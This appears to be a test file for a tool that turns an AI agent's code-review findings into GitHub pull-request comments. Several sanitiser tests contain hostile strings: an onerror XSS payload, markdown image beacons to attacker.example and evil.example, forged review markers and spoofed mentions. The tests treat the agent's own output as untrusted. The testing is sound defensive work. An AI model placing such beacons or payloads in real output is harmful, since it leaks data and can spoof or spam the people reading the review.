import { test } from "node:test";
import assert from "node:assert/strict";
import { parseDiff, resolveQuote, touchedPaths } from "../src/lib/diff.mjs";
import { anchorBelow, anchorBody, anchorEntries, anchorRow, anchorTotal, buildReview, existingMarkers, similar, summarise, wasReported } from "../src/lib/posting.mjs";

const DIFF = `diff --git a/src/services/scores.ts b/src/services/scores.ts
index 1111111..2222222 100644
--- a/src/services/scores.ts
+++ b/src/services/scores.ts
@@ -20,3 +20,8 @@ export async function loadScores(supabase: SupabaseClient, auditionId: string) {
-  const { data } = await supabase.from('Scores').select('*').eq('audition_id', auditionId).maybeSingle()
+  const { data } = await supabase.from('Scores').select('*').eq('audition_id', auditionId).single()
   return data
 }
+
+export async function loadAuditionForJudge(supabase: SupabaseClient, judgeId: string) {
+  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)
+  return data
+}
diff --git a/src/services/scores.test.ts b/src/services/scores.test.ts
--- a/src/services/scores.test.ts
+++ b/src/services/scores.test.ts
@@ -1,2 +1,6 @@
+it('loads an audition for the judge', async () => {
+  const result = await loadAuditionForJudge(mockClient, 'judge-1')
+  expect(result).toBeDefined()
+})
 export default {}
`;

const files = parseDiff(DIFF);

test("parses added and context lines with new-file numbers", () => {
  const scores = files.get("src/services/scores.ts");
  assert.ok(scores, "file present");
  assert.equal(scores.added[0].line, 20);
  assert.match(scores.added[0].text, /\.single\(\)$/);
  assert.deepEqual(
    scores.context.map((c) => c.line),
    [21, 22],
  );
  assert.equal(scores.added.at(-1).line, 27);
});

test("lists every touched path", () => {
  assert.deepEqual(touchedPaths(files).sort(), ["src/services/scores.test.ts", "src/services/scores.ts"]);
});

test("resolves a unique quote to its new-file line", () => {
  const hit = resolveQuote(
    files,
    "src/services/scores.ts",
    "  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)",
  );
  assert.equal(hit.line, 25);
  assert.equal(hit.side, "added");
});

test("an ambiguous quote resolves to nothing rather than a guess", () => {
  assert.equal(resolveQuote(files, "src/services/scores.ts", "  return data"), null);
});

test("an absent quote resolves to nothing", () => {
  assert.equal(resolveQuote(files, "src/services/scores.ts", "  const nope = 1"), null);
});

test("a quote that differs only by whitespace still resolves when unique", () => {
  const hit = resolveQuote(files, "src/services/scores.test.ts", "expect(result).toBeDefined()");
  assert.equal(hit.line, 3);
});

test("an unknown path resolves to nothing", () => {
  assert.equal(resolveQuote(files, "src/nope.ts", "anything"), null);
});

const findings = [
  {
    path: "src/services/scores.ts",
    name: "single-throws",
    quote: "  const { data } = await supabase.from('Scores').select('*').eq('audition_id', auditionId).single()",
    severity: "critical",
    confidence: 9,
    body: ".single() throws when a query returns more than one row.",
  },
  {
    path: "src/services/scores.ts",
    quote: "  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)",
    severity: "high",
    confidence: 9,
    body: "Event-scoped read without an event_id filter.",
  },
  { path: "src/services/scores.ts", quote: "  made up line", confidence: 9, severity: "high", body: "cannot be anchored" },
  { path: "src/services/scores.ts", quote: "  return data", confidence: 9, severity: "low", body: "ambiguous" },
  { path: "src/services/nope.ts", quote: "x", confidence: 9, severity: "low", body: "file not in diff" },
];

test("a finding anchored by line posts at that line", () => {
  const { posted, unplaced } = buildReview({
    findings: [{ path: "src/services/scores.ts", line: 25, severity: "high", confidence: 9, body: "not awaited" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 1);
  assert.equal(posted[0].line, 25);
  assert.equal(posted[0].clamped, false);
  assert.equal(unplaced.length, 0);
});

test("a line outside every hunk clamps to the nearest line in the diff instead of being lost", () => {
  // 5 is a base-branch line the diff never shows. GitHub cannot take it, and dropping the finding would throw away a
  // correct review, so it moves to the nearest line that exists and says it moved.
  const { posted } = buildReview({
    findings: [{ path: "src/services/scores.ts", line: 5, severity: "critical", confidence: 9, body: "wrong place" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 1);
  assert.equal(posted[0].line, 20);
  assert.equal(posted[0].clamped, true);
});

test("a path the diff never touches is reported outside the change, not posted and not dropped", () => {
  const { posted, unplaced, dropped } = buildReview({
    findings: [{ path: "README.md", line: 3, severity: "low", confidence: 9, body: "README now contradicts the code" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 0);
  assert.equal(dropped.length, 0);
  assert.equal(unplaced.length, 1);
  assert.equal(unplaced[0].path, "README.md");
});

test("posts what can be anchored and reports the rest as outside the diff", () => {
  const { posted, unplaced, dropped } = buildReview({ findings, diff: DIFF });
  assert.equal(posted.length, 2);
  assert.deepEqual(
    posted.map((p) => p.line),
    [20, 25],
  );
  // A finding the diff cannot carry is not dropped: the summary can name any file in the repository, and only the inline
  // channel is limited to the diff.
  assert.equal(unplaced.length, 3);
  assert.equal(dropped.length, 0);
  assert.ok(unplaced.every((d) => typeof d.reason === "string" && d.reason.length > 0));
  assert.match(posted[0].body, /^\*\*critical\*\* /);
  assert.match(posted[0].body, /<!-- ai-review:[0-9a-f]{16} -->$/);
});

test("the severity floor drops lower severities", () => {
  const { posted, dropped } = buildReview({ findings, diff: DIFF, floor: "critical" });
  assert.equal(posted.length, 1);
  assert.ok(dropped.some((d) => d.reason === "below critical"));
  // The notes file is the only place a below-floor finding stays readable, so the body has to survive the drop.
  assert.ok(dropped.every((d) => d.severity === undefined || d.body));
});

test("an identical finding twice in one review is posted once", () => {
  const { posted, dropped } = buildReview({ findings: [findings[0], findings[0]], diff: DIFF });
  assert.equal(posted.length, 1);
  assert.ok(dropped.some((d) => d.reason.includes("duplicate")));
});

test("a quote spanning two lines anchors on its first line", () => {
  const { posted, dropped } = buildReview({
    findings: [
      {
        path: "src/services/scores.ts",
        quote:
          "export async function loadAuditionForJudge(supabase: SupabaseClient, judgeId: string) {\n" +
          "  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)",
        severity: "medium",
        confidence: 9,
        body: "The model quoted the line it meant plus the one under it, which is what it does.",
      },
    ],
    diff: DIFF,
  });
  assert.equal(dropped.length, 0);
  assert.deepEqual(
    posted.map((p) => p.line),
    [24],
  );
});

test("markers in existing comments are read back so a re-run can skip them", () => {
  const { posted } = buildReview({ findings, diff: DIFF });
  const existing = posted.map((p) => ({ body: p.body, user: { login: "github-actions[bot]", type: "Bot" } }));
  const markers = existingMarkers(existing, { login: "github-actions[bot]" });
  assert.equal(markers.size, 2);
  assert.ok(markers.has(posted[0].marker));
  assert.equal(existingMarkers([{ body: "unrelated comment" }]).size, 0);
});

test("a re-run does not re-post a reworded finding, and one run still posts two defects on one line", () => {
  const original = buildReview({ findings: [findings[0]], diff: DIFF }).posted[0];

  // The marker is the place, so a push that re-runs the review with different words does not post a second comment.
  const reworded = buildReview({ findings: [{ ...findings[0], body: "The same defect, in different words." }], diff: DIFF }).posted[0];
  assert.equal(original.marker, reworded.marker, "a reworded finding is the same comment across runs");

  // Two different defects at one place are two comments, and they keep separate markers: a marker that only knows the place and
  // the severity suppresses the second one on the next run, silently - no comment, no summary, and a row claiming a comment that
  // is not there. The model names each defect and re-files by that name, so the name is what tells them apart across runs.
  const pair = buildReview({
    findings: [
      { ...findings[0], name: "not-awaited", body: "the builder is not awaited" },
      { ...findings[0], name: "error-discarded", body: "the error is discarded" },
    ],
    diff: DIFF,
  });
  assert.equal(pair.posted.length, 2, "two defects on one line both post");
  assert.notEqual(pair.posted[0].marker, pair.posted[1].marker, "and each has its own marker for the next run to read");

  // The same finding filed twice in one run is one comment.
  const twice = buildReview({ findings: [findings[0], { ...findings[0] }], diff: DIFF });
  assert.equal(twice.posted.length, 1);
  assert.ok(twice.dropped.some((d) => d.reason.includes("duplicate")));

  // A re-rating crosses the floor, so it has to be its own comment.
  const rerated = buildReview({ findings: [{ ...findings[0], severity: "medium" }], diff: DIFF }).posted[0];
  assert.notEqual(original.marker, rerated.marker);
});

test("a body cannot mention, beacon or run long", () => {
  const { posted } = buildReview({
    findings: [
      {
        ...findings[0],
        body:
          "ping @acme/security <img src=x onerror=alert(1)> ![beat](https://attacker.example/p?host=x) " +
          "and then a great deal of padding ".repeat(200),
      },
    ],
    diff: DIFF,
  });
  const body = posted[0].body;
  assert.ok(!/(?<!\\)@/.test(body), "every @ is escaped, so it cannot ping anyone");
  assert.ok(!body.includes("!["), "no image syntax: a remote image beacon is the leak");
  assert.ok(!/<img/i.test(body), "no raw HTML");
  assert.ok(body.length < 2200, "a body is capped");
  assert.match(body, /<!-- ai-review:[0-9a-f]{16} -->$/, "the marker survives the sanitiser");
});

test("the summary reports outside findings and dropped ones, and claims nothing about what was read", () => {
  const { posted, unplaced, dropped } = buildReview({ findings, diff: DIFF });
  const text = summarise({ posted, unplaced, dropped, turns: 12 });
  assert.match(text, /AI review: 2 inline comments/);
  // Outside the diff is a channel, not a rejection: the file is named so a reader can open it.
  assert.match(text, /Outside the change\*\* \(3\)/);
  assert.match(text, /src\/services\/scores\.ts/);
  assert.match(text, /12 turns/);
  assert.ok(!/Not reviewed/.test(text), "no claim about files the agent did or did not open");
});

test("a CRLF diff parses the same as an LF one", () => {
  const crlf = DIFF.replace(/\n/g, "\r\n");
  const filesCrlf = parseDiff(crlf);
  assert.deepEqual(touchedPaths(filesCrlf).sort(), touchedPaths(files).sort());
  const hit = resolveQuote(
    filesCrlf,
    "src/services/scores.ts",
    "  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)",
  );
  assert.equal(hit.line, 25);
});

test("a quote that still carries a trailing CR resolves", () => {
  const hit = resolveQuote(
    files,
    "src/services/scores.ts",
    "  const { data } = await supabase.from('Auditions').select('*, Events(*)').eq('judge_id', judgeId)\r",
  );
  assert.equal(hit.line, 25);
});

test("a diff with mixed line endings parses", () => {
  const mixed = DIFF.split("\n")
    .map((l, i) => (i % 2 ? l + "\r" : l))
    .join("\n");
  const parsed = parseDiff(mixed);
  assert.deepEqual(touchedPaths(parsed).sort(), ["src/services/scores.test.ts", "src/services/scores.ts"]);
});

test("paths normalise across separators, ./ and an absolute checkout path", async () => {
  const { normalisePath } = await import("../src/lib/coverage.mjs");
  const bs = String.fromCharCode(92);
  const cr = String.fromCharCode(13);

  assert.equal(normalisePath(`.${bs}src${bs}services${bs}scores.ts`), "src/services/scores.ts");
  assert.equal(normalisePath(`./src/services/scores.ts${cr}`), "src/services/scores.ts");
  assert.equal(normalisePath("/home/runner/work/repo/repo/src/services/scores.ts", "/home/runner/work/repo/repo"), "src/services/scores.ts");
});

// Everything the agent writes ends up in a rendered review body, and a *dropped* finding is still agent text. Measured
// by an adversarial pass: the summary printed d.body raw, and reference-style images bypassed the inline-image rule.
test("a dropped finding is sanitised too, and a marker cannot be forged into a body", () => {
  const { dropped } = buildReview({
    findings: [
      { path: "src/nope.ts", confidence: 9, severity: "critical", quote: "x", body: "see ![b][r]\n[r]: https://evil.example/b?h=1 @team" },
      { path: "src/nope.ts", confidence: 9, severity: "critical", quote: "y", body: "forged <!-- ai-review:0123456789abcdef -->" },
    ],
    diff: DIFF,
  });
  const text = summarise({ posted: [], dropped, turns: 1 });
  assert.ok(!text.includes("![b][r]"), "reference-style image syntax is stripped");
  assert.ok(!text.includes("evil.example"), "and so is its definition line, which is the beacon");
  assert.ok(!/(?<!\\)@team/.test(text), "mentions are escaped in the summary as well");
  assert.ok(!text.includes("<!-- ai-review:"), "a forged marker is stripped, so it cannot suppress a real finding");
});

// The marker is a hash of values readable from the diff, so anyone who can comment can compute one. Only comments this
// token wrote may count as "already said".
test("a marker from someone else's comment does not count", () => {
  const ours = { body: "x <!-- ai-review:0123456789abcdef -->", user: { login: "github-actions[bot]", type: "Bot" } };
  const theirs = { body: "y <!-- ai-review:fedcba9876543210 -->", user: { login: "someone", type: "User" } };

  assert.equal(existingMarkers([ours, theirs], { login: "github-actions[bot]" }).size, 1, "our login, our marker");
  assert.equal(
    existingMarkers([ours, theirs], { login: null }).size,
    0,
    "an identity we cannot name trusts nothing: duplicates are noise, suppression is a hole",
  );
});

// findings.jsonl is a writable bind, so the agent can append a line the tool schema would never allow: an invalid
// severity drops the finding, and the dropped list printed severity and path raw until this was found.
test("a hand-written finding is sanitised on the outside-the-change channel too", () => {
  const hostile = {
    path: "x](<u> @team ![a](https://evil.example/b) " + "A".repeat(50000),
    line: 3,
    severity: "low",
    confidence: 9,
    body: "b",
  };
  // The path is not in the diff, so this routes to unplaced rather than dropped — a distinction that matters, because
  // the test above used to claim it covered `dropped` while actually exercising the summary channel.
  const { dropped, unplaced } = buildReview({ findings: [hostile], diff: DIFF });
  assert.equal(dropped.length, 0);
  assert.equal(unplaced.length, 1);
  const text = summarise({ posted: [], unplaced, dropped, uncovered: [], turns: 1 });
  assert.ok(!/(?<!\\)@team/.test(text), "no mention survives");
  assert.ok(!text.includes("evil.example"), "no image survives");
  assert.ok(text.length < 2000, "and the line is capped, so it cannot fail the POST");
});

test("a line that is not a positive integer never reaches the poster", () => {
  // The findings file is a writable bind, so `line` can arrive from anything, not only the tool. `Number("")`,
  // `Number(true)` and `Number(null)` are all finite and would clamp to the first line of the first hunk.
  // A value that is present but unusable is not a location at all, so the finding is a missing field rather than an
  // outside-the-change report: there is nowhere to put it and nothing to anchor it to.
  for (const line of ["", true, null, 0, -4, 1.5, "abc"]) {
    const { posted, unplaced, dropped } = buildReview({
      findings: [{ path: "src/services/scores.ts", line, severity: "high", confidence: 9, body: "junk line" }],
      diff: DIFF,
    });
    assert.equal(posted.length, 0, `line=${JSON.stringify(line)} must not post`);
    assert.equal(dropped.length, 1, `line=${JSON.stringify(line)} is a missing field`);
    assert.equal(unplaced.length, 0);
  }
});

test("a range becomes one multi-line comment when both ends are in the diff", () => {
  const { posted } = buildReview({
    findings: [{ path: "src/services/scores.ts", line: 25, to: 27, severity: "high", confidence: 9, body: "spans three lines" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 1);
  assert.equal(posted[0].line, 27);
  assert.equal(posted[0].start_line, 25);
  assert.equal(posted[0].start_side, "RIGHT");
});

test("a range whose end is far outside the diff clamps into the file rather than spanning nothing", () => {
  const { posted } = buildReview({
    findings: [{ path: "src/services/scores.ts", line: 25, to: 900, severity: "high", confidence: 9, body: "end is far away" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 1);
  // The end clamps to the last postable line, so the comment still spans a real range instead of being dropped.
  assert.ok(posted[0].start_line <= posted[0].line);
});

// Context lines are only postable within three lines of an added one: GitHub computes its hunks at -U3 whatever the
// review asked git for, and a comment outside them fails the whole review POST with a 422.
test("a line only visible in the wide context is not treated as postable", () => {
  const { posted, unplaced } = buildReview({
    findings: [{ path: "src/services/scores.ts", line: 2, severity: "high", confidence: 9, body: "deep in the context" }],
    diff: DIFF,
  });
  assert.equal(posted.length, 1, "it still lands somewhere in the diff");
  assert.ok(posted[0].clamped, "and says that it moved");
  assert.equal(unplaced.length, 0);
});

test("the reporting block files by name and line, and does not ask for a quote", async () => {
  const { buildPrompt } = await import("../src/lib/prompt.mjs");
  const prompt = buildPrompt({ touched: ["a.ts"], baseRef: "origin/main", severityFloor: "medium" });
  const block = prompt.slice(prompt.indexOf("## Reporting"), prompt.indexOf("## When you are finished"));
  assert.ok(block.includes("name:"), "the name is asked for");
  assert.ok(block.includes("line:"), "the line is asked for");
  assert.ok(!block.includes("quote:"), "a quote is not");
});

// A finding the agent was not confident in used to arrive indistinguishable from one it was sure of.
test("a finding below the confidence floor is folded, not posted", () => {
  const sure = { ...findings[0], confidence: 9 };
  const shaky = { ...findings[0], body: "another concern", confidence: 4 };
  const { posted, dropped } = buildReview({ findings: [sure, shaky], diff: DIFF });
  assert.equal(posted.length, 1);
  assert.equal(posted[0].severity, "critical");
  assert.ok(dropped.some((d) => d.reason === "below confidence 7"));
  assert.ok(dropped.some((d) => d.confidence === 4), "the folded entry keeps the number, so the reader can see why");
});


test("two defects on one line are two comments; the same words twice are one", () => {
  // A hunk can hold more than one defect, so place alone cannot decide identity. Content can: two findings that say
  // different things are two comments, and the same finding filed twice is one.
  const two = buildReview({
    findings: [
      { name: "unawaited-query", path: "src/services/scores.ts", line: 25, severity: "high", confidence: 9, body: "the builder is not awaited" },
      { name: "unchecked-error", path: "src/services/scores.ts", line: 25, severity: "high", confidence: 9, body: "the error is discarded" },
    ],
    diff: DIFF,
  });
  assert.equal(two.posted.length, 2);
  assert.equal(two.dropped.length, 0);

  const same = buildReview({
    findings: [
      { name: "a", path: "src/services/scores.ts", line: 25, severity: "high", confidence: 9, body: "the builder is not awaited" },
      { name: "b", path: "src/services/scores.ts", line: 25, severity: "high", confidence: 9, body: "the  builder is not awaited " },
    ],
    diff: DIFF,
  });
  assert.equal(same.posted.length, 1, "whitespace and a different name are not different content");
  assert.ok(same.dropped.some((d) => d.reason.includes("duplicate")));
});

// Two hunks in one file, three added lines in the second: a range that starts in the first must not span them.
const TWO_HUNKS = `diff --git a/src/two.ts b/src/two.ts
--- a/src/two.ts
+++ b/src/two.ts
@@ -1,2 +1,2 @@
+const first = 1;
 const keep = 2;
@@ -40,2 +40,2 @@
+const second = 40;
 const tail = 41;
`;

test("a range that spans hunks posts as a single line", () => {
  const { posted } = buildReview({
    findings: [{ path: "src/two.ts", line: 1, to: 40, severity: "high", confidence: 9, body: "spans two hunks" }],
    diff: TWO_HUNKS,
  });
  assert.equal(posted.length, 1);
  assert.equal(posted[0].line, 1);
  assert.equal(posted[0].start_line, undefined, "GitHub rejects a multi-line comment across hunks");
});

test("a finding beside a deletion-only hunk still has a line to land on", () => {
  const deletionOnly = `diff --git a/src/gone.ts b/src/gone.ts
--- a/src/gone.ts
+++ b/src/gone.ts
@@ -1,3 +1,2 @@
 const a = 1;
-const removed = 2;
 const c = 3;
`;
  const { posted, unplaced } = buildReview({
    findings: [{ path: "src/gone.ts", line: 2, severity: "high", confidence: 9, body: "the removal loses a caller" }],
    diff: deletionOnly,
  });
  assert.equal(unplaced.length, 0, "a hunk that only deletes is still postable");
  assert.equal(posted.length, 1);
  // The removal position makes line 2 itself postable, so nothing has to move.
  assert.equal(posted[0].line, 2);
  assert.ok(!posted[0].clamped);
});

test("every marker in one body is read, not just the first", () => {
  const body = "outside:\n- a <!-- ai-review:aaaaaaaaaaaaaaaa -->\n- b <!-- ai-review:bbbbbbbbbbbbbbbb -->";
  const found = existingMarkers([{ user: { login: "github-actions[bot]" }, body }], { login: "github-actions[bot]" });
  assert.equal(found.size, 2);
  assert.ok(found.has("aaaaaaaaaaaaaaaa") && found.has("bbbbbbbbbbbbbbbb"));
});

test("the same place is not a duplicate when the words differ", () => {
  assert.equal(similar("the builder is not awaited, data is undefined", "the builder is not awaited — data is undefined!"), true);
  assert.equal(similar("the builder is not awaited", "the error is discarded and callers see null"), false);
});

test("a different outside-the-change finding is not swallowed by a shared marker", () => {
  // Two runs, same untouched file, same severity: the summary the first run posted carries a marker for its finding.
  const first = summarise({
    posted: [],
    unplaced: [{ path: "README.md", line: 3, confidence: 9, severity: "low", body: "the README still tells callers to use maybeSingle", marker: "aaaaaaaaaaaaaaaa" }],
    dropped: [],
    uncovered: [],
    turns: 3,
  });
  const found = existingMarkers([{ user: { login: "github-actions[bot]" }, body: first }], { login: "github-actions[bot]" });
  assert.equal(found.size, 1);

  // The same sentence again is already reported.
  assert.equal(
    wasReported(found, "aaaaaaaaaaaaaaaa", "the README still tells callers to use maybeSingle"),
    true,
    "the same words are a duplicate",
  );

  // A different defect on the same untouched file is not.
  assert.equal(
    wasReported(found, "aaaaaaaaaaaaaaaa", "the CHANGELOG section describing stock reads was never updated"),
    false,
    "different words are a new finding and must be reported",
  );
});

test("a diff that ends with a newline does not invent a line past the file", () => {
  // `text.split("\n")` leaves a trailing "" for a diff ending in a newline, and counting it as context offered one line
  // past the end of every file — measured on a 12-line file, which offered line 13. A finding then clamps onto it and
  // GitHub answers 422, losing the whole review.
  const tiny = ["diff --git a/x.ts b/x.ts", "--- a/x.ts", "+++ b/x.ts", "@@ -1,2 +1,3 @@", " const a = 1;", "+const b = 2;", " const c = 3;", ""].join("\n");
  const f = parseDiff(tiny).get("x.ts");
  assert.deepEqual(f.added.map((l) => l.line), [2]);
  assert.deepEqual(f.context.map((l) => l.line), [1, 3], "three lines in the file, three in the map");
});

// The anchor is the only PR-level state that can be edited: reviews cannot be. It is keyed by commit, so the same
// commit reviewed twice says one thing.
test("the anchor is one comment, keyed by commit, newest first, capped", () => {
  const entries = [
    { sha: "c93865e", result: "clean" },
    { sha: "9c7c3a1", result: "6 inline comments" },
    { sha: "840d1dc", result: "2 inline comments, 1 outside" },
  ];
  const text = anchorBody({ entries });
  assert.match(text, /<!-- ai-review:ai-review-anchor total=3 -->/, "the marker is how the next run finds it, and it counts");
  assert.match(text, /\| `c93865e` \| clean \|/);
  assert.match(text, /3 reviews, last at `c93865e`/);
  assert.match(text, /^\| `c93865e` \| clean \|$/m);
  assert.match(text, /^\| `840d1dc` \| 2 inline comments, 1 outside \|$/m);
  assert.match(text, /advisory only — this never blocks a merge/);
});

test("a re-review of one commit replaces its row instead of adding a second", () => {
  const before = anchorBody({ entries: [{ sha: "9c7c3a1", result: "6 inline comments" }, { sha: "840d1dc", result: "clean" }] });
  const earlier = anchorEntries(before);
  assert.deepEqual(earlier.map((e) => e.sha), ["9c7c3a1", "840d1dc"], "the table reads back");
  const entries = [{ sha: "9c7c3a1", result: "clean" }, ...earlier.filter((e) => e.sha !== "9c7c3a1")];
  const after = anchorBody({ entries });
  assert.equal(anchorEntries(after).filter((e) => e.sha === "9c7c3a1").length, 1, "one row for one commit");
  assert.match(after, /^\| `9c7c3a1` \| clean \|$/m, "the newer result wins");
});

test("a full sha and its short form are one row, because they are one commit", () => {
  const before = anchorBody({ entries: [{ sha: "9c7c3a107e14cc09f2e3e3d90a98736c44f322ac", result: "1 inline comment" }] });
  const earlier = anchorEntries(before);
  const entries = [{ sha: "9c7c3a1", result: "clean" }, ...earlier.filter((e) => String(e.sha).slice(0, 7) !== "9c7c3a1")];
  assert.equal(anchorEntries(anchorBody({ entries })).length, 1, "one row");
});

test("the anchor stays readable however long the pull request lives", () => {
  const entries = Array.from({ length: 13 }, (_, i) => ({ sha: `aaaaaa${i}`, result: "clean" }));
  const text = anchorBody({ entries });
  assert.equal(anchorEntries(text).length, 10, "ten rows");
  assert.match(text, /3 earlier reviews not shown/, "the count of hidden rows comes from the total, not from the visible rows");
});

// `ignore` was documented, validated and then never read: a repository's list of paths not to comment on had no effect, and a
// test that only checked the key parses would have missed it. This builds a review with the list set and one comment in it.
test("a path in the repository's ignore list is not commented on", async () => {
  const { buildReview } = await import("../src/lib/posting.mjs");
  const diff = [
    "diff --git a/src/services/scores.ts b/src/services/scores.ts",
    "--- a/src/services/scores.ts",
    "+++ b/src/services/scores.ts",
    "@@ -1,2 +1,3 @@",
    " const a = 1;",
    "+const b = 2;",
    " const c = 3;",
    "",
  ].join("\n");
  const finding = (name) => ({ name, path: "src/services/scores.ts", line: 2, severity: "high", confidence: 9, body: "b" });

  const review = buildReview({ findings: [finding("ignored")], diff, ignore: ["src/services/*"] });
  assert.equal(review.posted.length, 0, "nothing is commented on under an ignored path");
  assert.equal(review.dropped[0]?.reason, "ignored path", "and it says why");

  const kept = buildReview({ findings: [finding("kept")], diff, ignore: ["src/other/*"] });
  assert.equal(kept.posted.length, 1, "a path outside the list is commented on");
});

// The anchor shows ten rows and is the only copy of the history, so its count cannot come from the rows: after eleven reviews
// the header said "11 reviews" forever and "1 earlier review not shown" stayed at one. The marker carries the total now.
test("the anchor's count survives the cap on visible rows", () => {
  const rows = Array.from({ length: 25 }, (_, i) => ({ sha: (i + 1).toString(16).padStart(7, "0"), result: "clean" }));
  const text = anchorBody({ entries: rows.slice(0, 10), total: 25 });

  assert.match(text, /\*\*AI review\*\* — 25 reviews/, "the header reports every review, not the ten it displays");
  assert.match(text, /15 earlier reviews not shown/, "and the hidden count is the difference");

  // Read back: the total is in the marker, the rows are the rows.
  assert.equal(anchorEntries(text).length, 10, "ten rows are carried forward");
  assert.equal(anchorTotal(text), 25, "and the total is recovered from the marker");
  assert.equal(anchorTotal(anchorBody({ entries: rows.slice(0, 3) })), 3, "a short history needs no marker arithmetic");
});

// The anchor's result column is escaped for the table and read back out of the table, so reading the escaped value re-escapes it
// on the next write. Any result containing a pipe grew a backslash per review.
test("a result containing a pipe survives the anchor round trip unchanged", () => {
  const first = anchorBody({ entries: [{ sha: "c93865e", result: "clean | advisory" }] });
  const read = anchorEntries(first);
  assert.equal(read[0].result, "clean | advisory", "the value comes back as it went in");

  const second = anchorBody({ entries: read });
  assert.equal(anchorEntries(second)[0].result, "clean | advisory", "and a second write does not escape the escape");
  assert.equal((second.match(/\\\\\|/g) || []).length, (first.match(/\\\\\|/g) || []).length, "the table has the same escapes");
});

// The row is what a commit's review claims. An outside-the-diff finding that an earlier run already reported was still found, and
// a re-run that suppresses the duplicate must not rewrite the row as "clean".
test("an already-reported outside finding still counts as found", () => {
  const first = anchorRow({ outside: 1 });
  assert.equal(first.row, "1 outside", "the first run says what it found");

  const again = anchorRow({ outside: 0, outsideAlreadyReported: 1 });
  assert.equal(again.row, "1 outside", "a re-run that suppresses the duplicate says the same thing");
  assert.equal(anchorRow({}).row, "clean", "and a run that found nothing says clean");
  assert.equal(anchorRow({ fresh: 2, dropped: 1 }).row, "2 inline comments, 1 not posted");
});

// An anchor written before the count marker existed carries its total in the header. Reading only the marker let the number go
// backwards the first time a new deployment updated an old comment.
test("an anchor without a count marker keeps the count in its header", () => {
  const legacy = [
    "<!-- ai-review:ai-review-anchor -->",
    "**AI review** — 12 reviews, last at `c93865e`",
    "",
    "| commit | result |",
    "|---|---|",
    ...Array.from({ length: 10 }, (_, i) => "| `" + (i + 1).toString(16).padStart(7, "0") + "` | clean |"),
  ].join("\n");
  assert.equal(anchorTotal(legacy), 12, "the header's count is read when the marker has none");
  assert.equal(anchorTotal(anchorBody({ entries: anchorEntries(legacy), total: 13 })), 13, "and a written marker wins");
});

// `inline()` escapes `@` as well as the pipe; reading back only the pipe grew a backslash per write on any cell with an address.
test("a result containing a mention survives the round trip unchanged", () => {
  const first = anchorBody({ entries: [{ sha: "c93865e", result: "clean @someone" }] });
  assert.equal(anchorEntries(first)[0].result, "clean @someone");
  assert.equal(anchorEntries(anchorBody({ entries: anchorEntries(first) }))[0].result, "clean @someone");
});

// Every identity check in the poster fails closed, and this one is the newest: a stranger's review body carrying the same words
// must not be read as a record of our having said it, because that body is the only copy of an outside-the-diff finding.
test("reviews that are not ours are not a record of anything", async () => {
  const { oursOnly } = await import("../src/lib/posting.mjs");
  const reviews = [
    { body: "AI review: 1 outside.", user: { login: "geekreviewbot[bot]" } },
    { body: "AI review: 1 outside.", user: { login: "someone-else" } },
  ];
  assert.equal(oursOnly(reviews, "geekreviewbot[bot]").length, 1, "ours when we can name ourselves");
  assert.deepEqual(oursOnly(reviews, null), [], "and nothing at all when we cannot");
});

// The folded list lives in the anchor and is cumulative: a below-floor finding for commit A has no other durable copy, because the
// review that would carry it is only posted when there is something inline to say.
test("the folded findings carry forward, keyed by commit", () => {
  const a = { sha: "aaaaaaa", reason: "below medium", severity: "low", path: "a.ts", body: "one" };
  const b = { sha: "bbbbbbb", reason: "below high", severity: "low", path: "b.ts", body: "two" };

  const first = anchorBody({ entries: [{ sha: "aaaaaaa", result: "1 below the floor" }], below: [a] });
  assert.deepEqual(anchorBelow(first).map((d) => d.sha), ["aaaaaaa"], "one commit's finding is stored");

  const second = anchorBody({ entries: [{ sha: "bbbbbbb", result: "1 below the floor" }], below: [b, ...anchorBelow(first)] });
  assert.deepEqual(anchorBelow(second).map((d) => d.sha), ["bbbbbbb", "aaaaaaa"], "the next commit adds to the list, it does not replace it");
  assert.match(second, /1 below the floor/, "and the list is readable");
});

// The row and the list say the same number: a count in the table that the anchor does not show is a claim about the anchor's own
// contents that the anchor contradicts.
test("the row counts what the anchor lists", () => {
  assert.equal(anchorRow({ dropped: 2 }).row, "2 not posted");
  assert.equal(anchorRow({ dropped: 0 }).row, "clean", "a drop that is not a finding is not counted");
});
